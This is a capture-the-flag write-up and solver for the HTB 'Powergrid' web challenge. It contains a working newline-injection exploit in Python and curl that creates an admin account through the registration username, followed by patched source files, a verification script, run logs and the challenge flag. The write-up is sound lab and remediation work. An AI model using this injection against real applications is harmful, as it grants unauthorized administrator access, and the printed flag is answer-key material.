# POC :  HTB "Powergrid" Solver

**Challenge:** Powergrid (HTB Web, Easy, 260 XP)
**Target:** `http://154.57.164.66:43261/challenge` (editor at `/`)
**Flag:** `HTB{l3g4cy_db_w1th_crlf_2_pr1v_3sc4l4t10n}`
**Author:** ktito254 · 2026-12-21

---

## 1. Purpose

Reproduce the challenge end to end:

1. **Exploit** an unpatched instance by injecting a newline into the registration username,
   creating an `admin` record in `users.txt`, and logging in as that administrator.
2. **Remediate** the application by patching `routes/auth.js` and `utils/db.js`.
3. **Verify** with `/api/verify`, which returns the flag only when the injection is blocked,
   and run a regression check (injection `400`, normal registration `200`).

`poc_powergrid.py` auto-detects the target state and is idempotent: against an unpatched
instance it exploits and then patches; against an already-patched instance it skips the
exploit and re-verifies.

---

## 2. Target and Prerequisites

- Target: `http://154.57.164.66:43261` (app under `/challenge`, editor API at `/api`).
- Python 3.8+ with the standard library only (`urllib`, `json`, `hashlib`, `os`, `sys`, `time`).
- The solver expects `patch/auth.patched.js` and `patch/db.patched.js` next to itself. Their
  contents are in sections 5.2 and 5.3; they are also included in the challenge directory.

Useful endpoints:

| Endpoint | Purpose |
|----------|---------|
| `POST /challenge/api/auth/register` | Create a user (`username`, `password`) |
| `POST /challenge/api/auth/login` | Authenticate, set session cookie |
| `GET /challenge/dashboard` | Operator or admin page depending on session role |
| `GET /api/file?path=...` | Read an application source file (editor API) |
| `DELETE /api/delete` + `POST /api/create-file` | Replace a source file (create does not overwrite) |
| `POST /api/restart` | Restart the app process (reload modules; clears sessions) |
| `GET /api/verify` | Return the flag when the vulnerability is patched |

---

## 3. The Flaw in One Line

`POST /challenge/api/auth/register` passes the raw `username` to `addUser()`, which appends
`${username}|${sha256(password)}|${role}` to a newline-separated, pipe-delimited
`users.txt`. A `\n` in the username starts a new record, and the trailing `|hash|operator`
suffix lands on that new record :  so one request can create an `admin` account.

Payload (username):

```
poc|<sha256("PocPass1!")>|admin
poc
```

Resulting `users.txt` lines:

```
poc|55bca3782daf4978cd7669d166a347119252fbf9f04f73dd62eaa9b377126050|admin
poc|55bca3782daf4978cd7669d166a347119252fbf9f04f73dd62eaa9b377126050|operator
```

`authenticateUser()` returns the first `poc` record (admin), so login yields an admin session.

---

## 4. Exploit (Pre-Patch)

### 4.1 Python (no dependencies)

```python
import hashlib, json, urllib.request, urllib.error

BASE = "http://154.57.164.66:43261"
PW = "PocPass1!"

def post(path, payload):
    req = urllib.request.Request(
        BASE + path,
        data=json.dumps(payload).encode(),
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, r.read().decode(), r.headers.get("Set-Cookie")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(), e.headers.get("Set-Cookie")

digest = hashlib.sha256(PW.encode()).hexdigest()
username = f"poc|{digest}|admin\npoc"

print(post("/challenge/api/auth/register", {"username": username, "password": PW}))

status, body, cookie = post(
    "/challenge/api/auth/login", {"username": "poc", "password": PW}
)
print(status, body)

# Reuse the session cookie for the admin dashboard
cookie = cookie.split(";")[0] if cookie else None
req = urllib.request.Request(
    BASE + "/challenge/dashboard", headers={"Cookie": cookie}
)
with urllib.request.urlopen(req, timeout=10) as r:
    page = r.read().decode()
print("dashboard:", r.status, "ADMINISTRATOR CONTROL" in page)
```

Expected on an unpatched instance:

```
200 {"success":true,"message":"Registration successful"}
200 {"success":true,"message":"Login successful","user":{"username":"poc","role":"admin"}}
dashboard: 200 True
```

### 4.2 Equivalent curl (register only)

The username contains a newline, so it is easiest to build the JSON with a tool rather than
hand-writing it. A shell equivalent:

```bash
HASH=$(printf '%s' 'PocPass1!' | sha256sum | cut -d' ' -f1)
python3 - "$HASH" <<'PY' > /tmp/payload.json
import json, sys
print(json.dumps({"username": f"poc|{sys.argv[1]}|admin\npoc", "password": "PocPass1!"}))
PY
curl -s -X POST http://154.57.164.66:43261/challenge/api/auth/register \
  -H 'Content-Type: application/json' -d @/tmp/payload.json
```

Then log in and fetch the dashboard with a cookie jar (`-c`/`-b`) as shown in section 6.

---

## 5. Remediation and Flag

### 5.1 What to change

- **`routes/auth.js`** :  allowlist the username on login and register:
  `^[A-Za-z0-9._-]{1,64}$`; reject with `400 {"success":false,"error":"Invalid username"}`.
- **`utils/db.js`** :  defense in depth in `addUser()`:
  `if (typeof username !== 'string' || /[\r\n|]/.test(username) || username.length > 64) return false;`

### 5.2 `patch/auth.patched.js` (full replacement)

```javascript
import express from 'express';
import { authenticateUser, addUser } from '../utils/db.js';

const router = express.Router();

// Usernames must be simple identifiers: no whitespace, newlines, or the '|'
// field delimiter used by users.txt. Without this, a username such as
// "x|<hash>|admin\nx" injects an extra, attacker-controlled admin record.
const USERNAME_PATTERN = /^[A-Za-z0-9._-]{1,64}$/;

function isValidUsername(username) {
    return typeof username === 'string' && USERNAME_PATTERN.test(username);
}

// Login
router.post('/login', (req, res) => {
    const { username, password } = req.body;
    
    if (!username || !password) {
        return res.status(400).json({ success: false, error: 'Username and password required' });
    }

    if (!isValidUsername(username)) {
        return res.status(400).json({ success: false, error: 'Invalid username' });
    }
    
    const user = authenticateUser(username, password);

    console.log(user)
    if (!user) {
        return res.status(400).json({ success: false, error: 'Invalid credentials' });
    }
    
    // Set session
    req.session.username = user.username;
    req.session.role = user.role;
    
    res.json({ 
        success: true, 
        message: 'Login successful',
        user: {
            username: user.username,
            role: user.role
        }
    });
});

// Register
router.post('/register', (req, res) => {
    const { username, password } = req.body;
    
    if (!username || !password) {
        return res.status(400).json({ success: false, error: 'Username and password required' });
    }

    if (!isValidUsername(username)) {
        return res.status(400).json({ success: false, error: 'Invalid username' });
    }
    
    const success = addUser(username, password, 'operator');
    if (!success) {
        return res.status(400).json({ success: false, error: 'Username already exists or registration failed' });
    }
    
    // Auto-login after registration
    const user = authenticateUser(username, password);
    if (user) {
        req.session.username = user.username;
        req.session.role = user.role;
    }
    
    res.json({ success: true, message: 'Registration successful' });
});

// Logout
router.post('/logout', (req, res) => {
    req.session.destroy();
    res.json({ success: true, message: 'Logged out successfully' });
});

// Get current user
router.get('/user', (req, res) => {
    if (!req.session.username) {
        return res.status(401).json({ success: false, error: 'Not authenticated' });
    }
    
    res.json({ 
        success: true, 
        user: {
            username: req.session.username,
            role: req.session.role
        }
    });
});

export { router as authRoutes };
```

### 5.3 `patch/db.patched.js` (full replacement)

```javascript
import fs from 'fs';
import crypto from 'crypto';
import path from 'path';
import { fileURLToPath } from 'url';
import { dirname } from 'path';

const __filename = fileURLToPath(import.meta.url);
const __dirname = dirname(__filename);

const USERS_FILE = path.join(__dirname, '..', 'users.txt');

// Hash password using SHA256
export function hashPassword(password) {
    return crypto.createHash('sha256').update(password).digest('hex');
}

// Read users from text file
export function readUsers() {
    try {
        if (!fs.existsSync(USERS_FILE)) {
            return [];
        }

        const data = fs.readFileSync(USERS_FILE, 'utf8');
        const lines = data.trim().split('\n').filter(line => line.trim());

        const users = [];
        for (const line of lines) {
            try {
                const parts = line.split('|');
                if (parts.length !== 3) continue;
                const [username, password, role] = parts;
                users.push({
                    username: username.trim(),
                    password: password.trim(),
                    role: role.trim()
                });
            } catch (e) {
                // Skip this line if splitting or processing fails
                continue;
            }
        }
        return users;
    } catch (error) {
        console.error('Error reading users file:', error);
        return [];
    }
}

// Write users to text file
export function writeUsers(users) {
    try {
        const data = users.map(user => 
            `${user.username}|${user.password}|${user.role}`
        ).join('\n');
        
        fs.writeFileSync(USERS_FILE, data + '\n', 'utf8');
        return true;
    } catch (error) {
        console.error('Error writing users file:', error);
        return false;
    }
}

// Find user by username
export function findUserByUsername(username) {
    const users = readUsers();
    return users.find(user => user.username === username);
}

// Authenticate user
export function authenticateUser(username, password) {
    const user = findUserByUsername(username);
    if (!user) {
        return null;
    }
    
    const hashedPassword = hashPassword(password);
    if (user.password === hashedPassword) {
        return {
            username: user.username,
            role: user.role
        };
    }
    
    return null;
}

// Add new user
export function addUser(username, password, role = 'operator') {
    // Defense in depth: refuse usernames that could inject extra records
    // into the pipe-delimited users.txt or break its format.
    if (typeof username !== 'string' || /[\r\n|]/.test(username) || username.length > 64) {
        return false;
    }

    const users = readUsers();
    
    // Check if username already exists
    if (users.find(user => user.username === username)) {
        return false;
    }
    
    // Add new user
    const newUser = {
        username,
        password: hashPassword(password),
        role
    };
    
    users.push(newUser);
    return writeUsers(users);
}
```

### 5.4 Apply, restart, verify

```bash
python3 - <<'PY'
import json, pathlib, urllib.request, urllib.error

BASE = "http://154.57.164.66:43261/api"

def call(method, path, payload=None):
    data = json.dumps(payload).encode() if payload is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if data is not None:
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=30) as resp:
            return resp.status, resp.read().decode()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode()

for remote, local in [
    ("routes/auth.js", "patch/auth.patched.js"),
    ("utils/db.js", "patch/db.patched.js"),
]:
    call("DELETE", "/delete", {"path": remote})
    status, body = call("POST", "/create-file", {
        "path": remote,
        "content": pathlib.Path(local).read_text(),
    })
    print(remote, status, body.strip()[:120])
PY

# Restart and verify
curl -s -X POST http://154.57.164.66:43261/api/restart
sleep 6
curl -s http://154.57.164.66:43261/api/verify
```

Expected:

```
{"message":"Server Restarted!"}
{"flag":"HTB{l3g4cy_db_w1th_crlf_2_pr1v_3sc4l4t10n}"}
```

Or simply run the solver in section 6, which does all of the above.

---

## 6. End-to-End Solver

Save `poc_powergrid.py` and the two `patch/*.js` files in one directory, then:

```bash
python3 poc_powergrid.py
```

The script:

1. Tries the injection; a `200` means the target is vulnerable (and it proves admin access).
2. Uploads the patched `routes/auth.js` and `utils/db.js` if the fix markers are missing.
3. Calls `/api/restart`, waits, and calls `/api/verify`.
4. Runs a regression: the injection payload must return `400`, normal registration `200`.
5. Prints the flag and exits `0` only if verification and regression pass.

Full source:

```python
#!/usr/bin/env python3
"""
HTB Powergrid :  POC / solver (authorized lab use).

Phase 1 :  Exploit (only on an unpatched instance)
  POST /challenge/api/auth/register with a username containing "\n" injects an
  extra line into users.txt, e.g.:
      poc|<sha256(PASSWORD)>|admin
      poc|<sha256(PASSWORD)>|operator
  The second line is appended by addUser() itself, so a single username value
  creates a valid admin account. Logging in as poc yields an admin session and
  access to the admin dashboard.

Phase 2 :  Remediate and capture the flag
  PATCH routes/auth.js (username allowlist) and utils/db.js (defense in depth),
  restart the service, then GET /api/verify. The verifier returns the flag when
  the injection is no longer possible. A regression check confirms the payload
  now returns 400 while normal registration still works.

The script auto-detects whether the target is patched and is idempotent.
It expects patch/auth.patched.js and patch/db.patched.js next to itself.
"""

import hashlib
import json
import os
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

BASE = "http://154.57.164.66:43261"
HERE = os.path.dirname(os.path.abspath(__file__))
PATCH_DIR = os.path.join(HERE, "patch")

USER = "poc" + os.urandom(4).hex()
PASSWORD = "PocPass1!"


def api(method, path, payload=None, cookie=None):
    """Call the challenge API. Returns (status, body, set_cookie)."""
    data = json.dumps(payload).encode() if payload is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if data is not None:
        req.add_header("Content-Type", "application/json")
    if cookie:
        req.add_header("Cookie", cookie)
    try:
        with urllib.request.urlopen(req, timeout=30) as resp:
            return resp.status, resp.read().decode(), resp.headers.get("Set-Cookie")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode(), exc.headers.get("Set-Cookie")


def app_get(path, cookie=None):
    return api("GET", path, cookie=cookie)


def app_post(path, payload, cookie=None):
    return api("POST", path, payload, cookie=cookie)


def read_file(path):
    status, body, _ = app_get("/api/file?path=" + urllib.parse.quote(path, safe="/"))
    if status != 200:
        raise RuntimeError(f"read {path}: HTTP {status} {body[:200]}")
    return json.loads(body)["content"]


def write_file(path, content):
    api("DELETE", "/api/delete", {"path": path})
    status, body, _ = api("POST", "/api/create-file", {"path": path, "content": content})
    if status != 200:
        raise RuntimeError(f"write {path}: HTTP {status} {body[:200]}")


def login(username, password):
    status, body, cookie = app_post(
        "/challenge/api/auth/login", {"username": username, "password": password}
    )
    return status, body, cookie.split(";")[0] if cookie else None


def attempt_exploit():
    """Try to create an admin via the newline injection. Returns (ok, detail)."""
    digest = hashlib.sha256(PASSWORD.encode()).hexdigest()
    username = f"{USER}|{digest}|admin\n{USER}"
    status, body, _ = app_post(
        "/challenge/api/auth/register", {"username": username, "password": PASSWORD}
    )
    if status != 200:
        return False, f"register rejected (HTTP {status}): {body.strip()[:160]}"

    status, body, cookie = login(USER, PASSWORD)
    if status != 200:
        return False, f"register accepted but login failed (HTTP {status}): {body.strip()[:160]}"

    role = json.loads(body).get("user", {}).get("role")
    dash_status, dash_body, _ = app_get("/challenge/dashboard", cookie=cookie)
    if role == "admin" and dash_status == 200 and "ADMINISTRATOR CONTROL" in dash_body:
        return True, "admin session established; /dashboard serves the admin panel"
    return False, f"unexpected result: role={role!r} dashboard_http={dash_status}"


def apply_patch():
    """Upload the patched sources if the markers are missing. Returns changed paths."""
    changed = []
    auth_path = os.path.join(PATCH_DIR, "auth.patched.js")
    db_path = os.path.join(PATCH_DIR, "db.patched.js")

    if "USERNAME_PATTERN" not in read_file("routes/auth.js"):
        write_file("routes/auth.js", open(auth_path).read())
        changed.append("routes/auth.js")

    if "Defense in depth" not in read_file("utils/db.js"):
        write_file("utils/db.js", open(db_path).read())
        changed.append("utils/db.js")

    return changed


def restart():
    status, body, _ = api("POST", "/api/restart")
    if status != 200:
        raise RuntimeError(f"restart failed: HTTP {status} {body[:200]}")
    time.sleep(6)


def verify():
    return api("GET", "/api/verify")


def regression():
    """Confirm the injection is blocked and normal registration still works."""
    digest = hashlib.sha256(PASSWORD.encode()).hexdigest()
    username = f"{USER}|{digest}|admin\n{USER}"
    inj_status, inj_body, _ = app_post(
        "/challenge/api/auth/register", {"username": username, "password": PASSWORD}
    )
    normal = f"pocnorm{int(time.time())}"
    norm_status, norm_body, _ = app_post(
        "/challenge/api/auth/register", {"username": normal, "password": "NormalPass1!"}
    )
    return inj_status, inj_body, norm_status, norm_body


def main():
    print(f"[*] Target: {BASE}")
    print(f"[*] Exploit account: {USER}")

    vulnerable, detail = attempt_exploit()
    if vulnerable:
        print("[+] VULNERABLE: newline injection accepted")
        print(f"    {detail}")
    else:
        print("[+] Target looks patched (injection rejected): " + detail)

    changed = apply_patch()
    print(f"[*] Patch: {', '.join(changed) if changed else 'already present'}")

    restart()

    status, body, _ = verify()
    print(f"[*] /api/verify -> HTTP {status}: {body.strip()}")
    if status != 200:
        print("[-] Verify failed; the patch may not have taken effect.")
        return 1

    flag = json.loads(body)["flag"]
    print(f"[+] FLAG: {flag}")

    inj_status, inj_body, norm_status, norm_body = regression()
    print(f"[*] Regression: injection HTTP {inj_status} ({inj_body.strip()[:120]})")
    print(f"[*] Regression: normal registration HTTP {norm_status} ({norm_body.strip()[:120]})")

    ok = inj_status == 400 and norm_status == 200
    print("[+] Regression passed" if ok else "[-] Regression failed")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
```

### 6.1 Actual run :  unpatched instance (full path)

```
[*] Target: http://154.57.164.66:43261
[*] Exploit account: p0cdcd310
[+] VULNERABLE: newline injection accepted
    admin session established; /dashboard serves the admin panel
[*] Patch: routes/auth.js, utils/db.js
[*] /api/verify -> HTTP 200: {"flag":"HTB{l3g4cy_db_w1th_crlf_2_pr1v_3sc4l4t10n}"}
[+] FLAG: HTB{l3g4cy_db_w1th_crlf_2_pr1v_3sc4l4t10n}
[*] Regression: injection HTTP 400 ("Invalid username")
[*] Regression: normal registration HTTP 200 ("Registration successful")
[+] Regression passed
EXIT:0
```

### 6.2 Actual run :  already-patched instance (idempotent path)

```
[*] Target: http://154.57.164.66:43261
[*] Exploit account: pocXXXXXXXX
[+] Target looks patched (injection rejected): register rejected (HTTP 400): {"success":false,"error":"Invalid username"}
[*] Patch: already present
[*] /api/verify -> HTTP 200: {"flag":"HTB{l3g4cy_db_w1th_crlf_2_pr1v_3sc4l4t10n}"}
[+] FLAG: HTB{l3g4cy_db_w1th_crlf_2_pr1v_3sc4l4t10n}
[*] Regression: injection HTTP 400 ("Invalid username")
[*] Regression: normal registration HTTP 200 ("Registration successful")
[+] Regression passed
EXIT:0
```

---

## 7. Equivalent curl Walkthrough

Exploit (register), using a pre-built JSON payload because the username contains a newline:

```bash
HASH=$(printf '%s' 'PocPass1!' | sha256sum | cut -d' ' -f1)
python3 - "$HASH" > /tmp/payload.json <<'PY'
import json, sys
print(json.dumps({"username": f"poc|{sys.argv[1]}|admin\npoc", "password": "PocPass1!"}))
PY

curl -s -X POST http://154.57.164.66:43261/challenge/api/auth/register \
  -H 'Content-Type: application/json' -d @/tmp/payload.json

curl -s -c /tmp/cj.txt -X POST http://154.57.164.66:43261/challenge/api/auth/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"poc","password":"PocPass1!"}'

curl -s -b /tmp/cj.txt http://154.57.164.66:43261/challenge/dashboard \
  | grep -o 'ADMINISTRATOR CONTROL CENTER'
```

After patching, the same register request returns:

```json
{"success":false,"error":"Invalid username"}
```

and:

```bash
curl -s http://154.57.164.66:43261/api/verify
# {"flag":"HTB{l3g4cy_db_w1th_crlf_2_pr1v_3sc4l4t10n}"}
```

---

## 8. Verification Performed

| Check | Method | Result |
|-------|--------|--------|
| Vulnerability confirmed | Injection register + admin login + dashboard | `200`/admin/admin panel |
| Pre-patch verifier | `GET /api/verify` | `400` not patched |
| Patch applied | Marker checks on served `auth.js`/`db.js` | Present |
| Post-patch verifier | `GET /api/verify` | `200` flag |
| Injection blocked | Replay payload after patch | `400 Invalid username` |
| No collateral damage | Normal registration after patch | `200` |
| End-to-end reproducibility | Revert sources, restart, run solver | Exploit → patch → flag → regression, exit `0` |
| Idempotence | Run solver again on patched target | Patched path, flag, regression pass, exit `0` |

The live target was left patched. The `users.txt` accumulates accounts (including test and
earlier-activity accounts); the solver uses a random username so it is unaffected by prior
records.

---

## 9. Notes

- The exploit requires an **unpatched** instance. On the current (patched) target the
  exploit phase returns `400` and the script takes the verification path.
- `/api/restart` restarts the app process: edits persist, in-memory sessions are cleared.
  If the container is rebuilt from the original image, reapply the patch.
- `create-file` does not overwrite; delete the path first (the solver does this).
- The editor's own Socket.IO auto-save can replace files without the delete/create dance,
  but the HTTP route used here is explicit and scriptable.
- This is an authorized Hack The Box lab challenge; do not use the technique against systems
  without authorization.